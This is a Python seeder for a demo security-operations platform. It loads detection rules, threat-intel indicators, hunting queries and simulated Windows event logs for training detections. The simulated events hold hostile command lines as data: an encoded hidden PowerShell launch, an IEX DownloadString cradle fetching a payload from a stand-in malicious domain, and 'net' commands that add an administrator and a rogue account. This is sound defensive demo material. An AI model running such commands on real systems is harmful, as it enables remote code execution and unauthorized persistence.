"""Initial database seeder for demo mode (clearly tagged as simulated telemetry)."""

from datetime import datetime, timedelta, timezone
import json
from sqlalchemy.orm import Session

from app.auth import hash_password
from app.config import get_settings
from app.models import (
    DetectionRule,
    Incident,
    IncidentNote,
    IncidentTimeline,
    SavedHuntingQuery,
    SecurityEvent,
    SystemSetting,
    ThreatIOC,
    User,
)
from app.services.detection_engine import compute_event_hash, run_detection_engine, sync_endpoint_from_event
from app.services.detection_rule_service import ensure_rule_baseline_versions
from app.services.playbook_service import ensure_builtin_playbooks
from app.services.splunk_service import SPL_QUERY_LIBRARY


def seed_database(db: Session) -> None:
    settings = get_settings()

    # Always ensure the 7 core detection rules exist
    if db.query(DetectionRule).count() == 0:
        default_rules = [
            DetectionRule(
                rule_key="brute_force_login",
                name="Brute-Force Login Attempts",
                description="Detects repeated Windows Event ID 4625 failed logon attempts from a single source IP within a short time window.",
                severity="high",
                event_ids="4625",
                threshold=5,
                time_window_minutes=15,
                enabled=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1110.001",
                spl_query=SPL_QUERY_LIBRARY["brute_force_login"]["spl"],
            ),
            DetectionRule(
                rule_key="multiple_failed_auth",
                name="Multiple Failed Authentication Attempts",
                description="Correlates failed Kerberos/NTLM/Windows authentications (4625, 4771, 4776) targeting an account.",
                severity="medium",
                event_ids="4625,4771,4776",
                threshold=4,
                time_window_minutes=20,
                enabled=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1110.003",
                spl_query=SPL_QUERY_LIBRARY["multiple_failed_auth"]["spl"],
            ),
            DetectionRule(
                rule_key="suspicious_powershell",
                name="Suspicious PowerShell Execution",
                description="Detects encoded, hidden, or download-cradle PowerShell execution via Event ID 4104, 4688, and Sysmon Event ID 1.",
                severity="critical",
                event_ids="4104,4688,1",
                threshold=1,
                time_window_minutes=30,
                enabled=True,
                mitre_tactic="Execution",
                mitre_technique="T1059.001",
                spl_query=SPL_QUERY_LIBRARY["suspicious_powershell"]["spl"],
            ),
            DetectionRule(
                rule_key="privilege_escalation",
                name="Privilege Escalation Indicators",
                description="Identifies privileged group additions (4728/4732), special privilege assignments (4672), or Sysmon Event 10 LSASS access.",
                severity="critical",
                event_ids="4672,4728,4732,10",
                threshold=1,
                time_window_minutes=30,
                enabled=True,
                mitre_tactic="Privilege Escalation",
                mitre_technique="T1068 / T1003.001",
                spl_query=SPL_QUERY_LIBRARY["privilege_escalation"]["spl"],
            ),
            DetectionRule(
                rule_key="unauthorized_account_creation",
                name="Unauthorized Account Creation",
                description="Alerts on Windows Event ID 4720 user account creation outside approved provisioning workflows.",
                severity="high",
                event_ids="4720",
                threshold=1,
                time_window_minutes=60,
                enabled=True,
                mitre_tactic="Persistence",
                mitre_technique="T1136.001",
                spl_query=SPL_QUERY_LIBRARY["unauthorized_account_creation"]["spl"],
            ),
            DetectionRule(
                rule_key="suspicious_user_login",
                name="Suspicious User Login Activity",
                description="Detects successful Event ID 4624 logons from threat-intel flagged IPs, external RDP (Type 10), or off-hours anomalies.",
                severity="high",
                event_ids="4624",
                threshold=1,
                time_window_minutes=60,
                enabled=True,
                mitre_tactic="Initial Access",
                mitre_technique="T1078",
                spl_query=SPL_QUERY_LIBRARY["suspicious_user_login"]["spl"],
            ),
            DetectionRule(
                rule_key="fail_then_success",
                name="Repeated Auth Failures Followed by Success",
                description="Correlates N failed logons (4625) followed chronologically by a successful logon (4624) indicating likely credential compromise.",
                severity="critical",
                event_ids="4625,4624",
                threshold=3,
                time_window_minutes=30,
                enabled=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1110",
                spl_query=SPL_QUERY_LIBRARY["fail_then_success"]["spl"],
            ),
        ]
        db.add_all(default_rules)
        db.commit()

    ensure_rule_baseline_versions(db)
    ensure_builtin_playbooks(db)

    # Ensure default RBAC users exist
    if db.query(User).count() == 0:
        users = [
            User(
                username=settings.DEMO_ADMIN_USERNAME,
                email="admin@warden-soc.local",
                full_name="Alex Mercer (SOC Lead)",
                hashed_password=hash_password(settings.DEMO_ADMIN_PASSWORD),
                role="admin",
            ),
            User(
                username=settings.DEMO_ANALYST_USERNAME,
                email="analyst@warden-soc.local",
                full_name="Maya Lin (Tier-2 SOC Analyst)",
                hashed_password=hash_password(settings.DEMO_ANALYST_PASSWORD),
                role="soc_analyst",
            ),
            User(
                username=settings.DEMO_VIEWER_USERNAME,
                email="viewer@warden-soc.local",
                full_name="SOC Auditor (Read-Only)",
                hashed_password=hash_password(settings.DEMO_VIEWER_PASSWORD),
                role="viewer",
            ),
        ]
        db.add_all(users)
        db.commit()

    # Default system settings
    if db.query(SystemSetting).count() == 0:
        db.add_all([
            SystemSetting(
                key="siem_operating_mode",
                value="simulated_demo" if not settings.splunk_configured else "splunk_live",
                description="Current telemetry mode (simulated_demo vs splunk_live).",
                updated_by="system",
            ),
            SystemSetting(
                key="auto_detect_on_ingest",
                value="true",
                description="Automatically run detection engine whenever new events are ingested.",
                updated_by="system",
            ),
            SystemSetting(
                key="retention_days",
                value="90",
                description="Retention window for local alert and event cache.",
                updated_by="system",
            ),
        ])
        db.commit()

    if not settings.SEED_DEMO_DATA:
        return

    # Seed reusable Threat Hunting query templates
    if db.query(SavedHuntingQuery).count() == 0:
        db.add_all([
            SavedHuntingQuery(
                name="Hunt Encoded PowerShell & Download Cradles",
                description="Finds obfuscated PowerShell executions (-EncodedCommand, IEX, DownloadString) across Event ID 4104, 4688, and Sysmon 1.",
                spl_query='index=windows_security (EventCode=4104 OR EventCode=4688 OR EventCode=1) | search powershell ("-EncodedCommand" OR "IEX" OR "DownloadString")',
                filters_json='{"time_range":"24h"}',
                created_by="system",
                is_template=True,
            ),
            SavedHuntingQuery(
                name="Hunt Brute-Force & RDP Logon Failures",
                description="Identifies repeated Event ID 4625 logon failures from external or suspicious IP addresses.",
                spl_query='index=windows_security sourcetype="WinEventLog:Security" EventCode=4625 | stats count by IpAddress, TargetUserName, host',
                filters_json='{"event_id":4625,"time_range":"24h"}',
                created_by="system",
                is_template=True,
            ),
            SavedHuntingQuery(
                name="Hunt LSASS Credential Access (Sysmon 10)",
                description="Searches Sysmon ProcessAccessed (Event ID 10) targeting lsass.exe memory.",
                spl_query='index=windows_security EventCode=10 TargetImage="*lsass.exe" | table _time host User SourceImage CommandLine',
                filters_json='{"event_id":10,"time_range":"7d"}',
                created_by="system",
                is_template=True,
            ),
            SavedHuntingQuery(
                name="Hunt Unauthorized Local Account Creation",
                description="Detects Event ID 4720 user creation and privilege group modifications (4732).",
                spl_query='index=windows_security (EventCode=4720 OR EventCode=4732) | table _time host TargetUserName CommandLine',
                filters_json='{"event_id":4720,"time_range":"7d"}',
                created_by="system",
                is_template=True,
            ),
        ])
        db.commit()

    # Seed Threat Intelligence IOCs
    if db.query(ThreatIOC).count() == 0:
        iocs = [
            ThreatIOC(
                indicator="185.220.101.47",
                ioc_type="ip",
                threat_level="malicious",
                category="Brute Force / Tor Exit Node",
                source="WARDEN Threat Feed",
                confidence=94,
                description="Observed conducting high-volume RDP and SMB credential stuffing against Windows endpoints.",
                hit_count=6,
            ),
            ThreatIOC(
                indicator="91.240.118.172",
                ioc_type="ip",
                threat_level="malicious",
                category="C2 Infrastructure",
                source="WARDEN Threat Feed",
                confidence=91,
                description="Known Cobalt Strike / PowerShell stage-2 payload staging server.",
                hit_count=3,
            ),
            ThreatIOC(
                indicator="45.155.205.93",
                ioc_type="ip",
                threat_level="suspicious",
                category="Credential Spraying",
                source="AbuseIPDB Community",
                confidence=78,
                description="Automated Kerberos/NTLM password spraying scanner.",
                hit_count=4,
            ),
            ThreatIOC(
                indicator="cdn-update-telemetry.xyz",
                ioc_type="domain",
                threat_level="malicious",
                category="Malware Staging Domain",
                source="WARDEN Threat Feed",
                confidence=89,
                description="Lookalike domain hosting obfuscated PowerShell droppers.",
                hit_count=2,
            ),
            ThreatIOC(
                indicator="8.8.8.8",
                ioc_type="ip",
                threat_level="clean",
                category="Trusted Public DNS",
                source="Allowlist",
                confidence=99,
                description="Google Public DNS resolver.",
                hit_count=0,
            ),
        ]
        db.add_all(iocs)
        db.commit()

    # Seed realistic synthetic Windows Security & Sysmon events
    if db.query(SecurityEvent).count() == 0:
        now = datetime.now(timezone.utc)
        sample_events = []

        def make_ev(
            uid: str,
            mins_ago: int,
            eid: int,
            src_type: str,
            channel: str,
            host: str,
            user: str,
            src_ip: str,
            status: str,
            sev: str,
            desc: str,
            proc: str = None,
            cmd: str = None,
            parent: str = None,
            ltype: int = None,
        ) -> SecurityEvent:
            ts = now - timedelta(minutes=mins_ago)
            raw = {
                "EventID": eid,
                "TimeCreated": ts.isoformat(),
                "Computer": host,
                "Channel": channel,
                "TargetUserName": user,
                "IpAddress": src_ip,
                "ProcessName": proc,
                "CommandLine": cmd,
                "LogonType": ltype,
                "Simulated": True,
            }
            ev_hash = compute_event_hash(ts, eid, host, user, src_ip, cmd, desc)
            return SecurityEvent(
                event_uid=uid,
                timestamp=ts,
                event_id=eid,
                source_type=src_type,
                channel=channel,
                hostname=host,
                username=user,
                source_ip=src_ip,
                process_name=proc,
                command_line=cmd,
                parent_process=parent,
                logon_type=ltype,
                status=status,
                severity=sev,
                description=desc,
                raw_log=json.dumps(raw),
                data_source="simulated",
                event_hash=ev_hash,
            )

        # Normal baseline events across 5 monitored Windows hosts
        baseline_hosts = [
            ("WIN-DC-01", "svc_backup", "10.10.1.15"),
            ("WIN-WKSTN-04", "j.miller", "10.10.20.44"),
            ("WIN-FIN-02", "s.patel", "10.10.22.18"),
            ("WIN-SQL-01", "svc_sql", "10.10.5.30"),
            ("WIN-DEV-09", "d.chen", "10.10.30.19"),
        ]
        for idx, (h, u, ip) in enumerate(baseline_hosts):
            sample_events.append(
                make_ev(
                    f"EVT-BASE-{idx + 1:03d}",
                    mins_ago=180 - idx * 25,
                    eid=4624,
                    src_type="WindowsSecurity",
                    channel="Security",
                    host=h,
                    user=u,
                    src_ip=ip,
                    status="success",
                    sev="low",
                    desc=f"Standard interactive/service logon succeeded for {u}",
                    ltype=2,
                )
            )

        # Scenario 1 & 7: Brute force + fail then success on WIN-DC-01
        for i in range(6):
            sample_events.append(
                make_ev(
                    f"EVT-BF-{i + 1:03d}",
                    mins_ago=12 - i,
                    eid=4625,
                    src_type="WindowsSecurity",
                    channel="Security",
                    host="WIN-DC-01",
                    user="admin_ops",
                    src_ip="185.220.101.47",
                    status="failure",
                    sev="high",
                    desc="An account failed to log on (0xC000006A bad password) via RDP",
                    ltype=10,
                )
            )
        sample_events.append(
            make_ev(
                "EVT-BF-SUCC-001",
                mins_ago=5,
                eid=4624,
                src_type="WindowsSecurity",
                channel="Security",
                host="WIN-DC-01",
                user="admin_ops",
                src_ip="185.220.101.47",
                status="success",
                sev="critical",
                desc="Successful RDP logon (LogonType 10) immediately after 6 failed attempts",
                ltype=10,
            )
        )

        # Scenario 2: Multiple failed Kerberos/NTLM auth for s.patel
        for i, eid in enumerate([4625, 4771, 4776, 4625]):
            sample_events.append(
                make_ev(
                    f"EVT-MFA-{i + 1:03d}",
                    mins_ago=14 - i,
                    eid=eid,
                    src_type="WindowsSecurity",
                    channel="Security",
                    host="WIN-FIN-02",
                    user="s.patel",
                    src_ip="45.155.205.93",
                    status="failure",
                    sev="medium",
                    desc=f"Repeated authentication failure (Event ID {eid}) for s.patel",
                    ltype=3,
                )
            )

        # Scenario 3: Suspicious PowerShell (Sysmon 1 & 4104)
        sample_events.append(
            make_ev(
                "EVT-PS-001",
                mins_ago=9,
                eid=1,
                src_type="Sysmon",
                channel="Microsoft-Windows-Sysmon/Operational",
                host="WIN-WKSTN-04",
                user="j.miller",
                src_ip="10.10.20.44",
                status="warning",
                sev="critical",
                desc="Sysmon Process Create: Encoded hidden PowerShell launched by WINWORD.EXE",
                proc="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                cmd="powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
                parent="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            )
        )
        sample_events.append(
            make_ev(
                "EVT-PS-002",
                mins_ago=8,
                eid=4104,
                src_type="PowerShell",
                channel="Microsoft-Windows-PowerShell/Operational",
                host="WIN-WKSTN-04",
                user="j.miller",
                src_ip="91.240.118.172",
                status="warning",
                sev="critical",
                desc="PowerShell ScriptBlock Logging captured remote IEX DownloadString cradle",
                proc="powershell.exe",
                cmd="IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-telemetry.xyz/payload.ps1')",
            )
        )

        # Scenario 4: Privilege Escalation (4732 + Sysmon 10)
        sample_events.append(
            make_ev(
                "EVT-PE-001",
                mins_ago=7,
                eid=4732,
                src_type="WindowsSecurity",
                channel="Security",
                host="WIN-SQL-01",
                user="j.miller",
                src_ip="10.10.20.44",
                status="warning",
                sev="critical",
                desc="Member j.miller was added to privileged local group 'Administrators'",
                proc="net.exe",
                cmd="net localgroup Administrators j.miller /add",
            )
        )

        # Scenario 5: Unauthorized Account Creation (4720)
        sample_events.append(
            make_ev(
                "EVT-UA-001",
                mins_ago=6,
                eid=4720,
                src_type="WindowsSecurity",
                channel="Security",
                host="WIN-DC-01",
                user="svc_shadow",
                src_ip="185.220.101.47",
                status="warning",
                sev="high",
                desc="Unauthorized local/domain user account 'svc_shadow' created outside change window",
                proc="net1.exe",
                cmd="net user svc_shadow /add",
            )
        )

        db.add_all(sample_events)
        db.flush()
        for ev in sample_events:
            sync_endpoint_from_event(db, ev)
        db.commit()

        # Run detection engine so initial alerts are generated dynamically from the events
        alerts = run_detection_engine(db, lookback_hours=24)

        # Create 1 active sample incident linked to the highest severity alert
        if alerts and db.query(Incident).count() == 0:
            top_alert = sorted(alerts, key=lambda a: {"critical": 0, "high": 1, "medium": 2, "low": 3}.get(a.severity, 4))[0]
            ack_time = top_alert.detected_at + timedelta(minutes=4)
            inc = Incident(
                incident_uid="INC-2026-001",
                title=f"Active Investigation: {top_alert.title}",
                severity=top_alert.severity,
                status="investigating",
                assigned_to="analyst",
                created_by="admin",
                summary="Escalated automatically during initial SOC triage. Reviewing endpoint telemetry, Sysmon lineage, and external IP indicators.",
                acknowledged_at=ack_time,
            )
            db.add(inc)
            db.flush()
            top_alert.incident_id = inc.id
            top_alert.status = "investigating"
            top_alert.acknowledged_at = ack_time
            db.add(
                IncidentNote(
                    incident_id=inc.id,
                    author="analyst",
                    content="Confirmed anomalous activity on target endpoint. Cross-checking source IP against Threat Intelligence feed.",
                )
            )
            db.add(
                IncidentTimeline(
                    incident_id=inc.id,
                    actor="admin",
                    action="Incident Created",
                    details=f"Escalated from alert {top_alert.alert_uid} ({top_alert.severity.upper()}).",
                )
            )
            db.add(
                IncidentTimeline(
                    incident_id=inc.id,
                    actor="analyst",
                    action="Status Updated -> investigating",
                    details="Assigned Tier-2 analyst and initiated endpoint process tree triage.",
                )
            )
            db.commit()
